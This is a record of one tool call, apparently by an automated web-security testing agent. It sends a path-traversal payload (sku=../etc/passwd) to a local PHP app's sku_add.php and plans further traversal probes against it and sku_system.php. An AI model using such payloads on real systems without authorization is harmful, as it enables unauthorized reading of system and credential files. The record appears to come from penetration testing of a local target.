# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; check response for directory listings or file content indicators","directly_call_identifier":"test_sku_add_path_traversal","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"sku=../etc/passwd\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"next_movements":[{"content":"对sku_add.php发送路径遍历Payload（../、..%2f等），检查响应是否包含目录列表或文件内容","id":"test_sku_add_path_traversal","op":"add"},{"content":"对sku_system.php发送路径遍历Payload，检查响应差异","id":"test_sku_system_path_traversal","op":"add"}]}
```

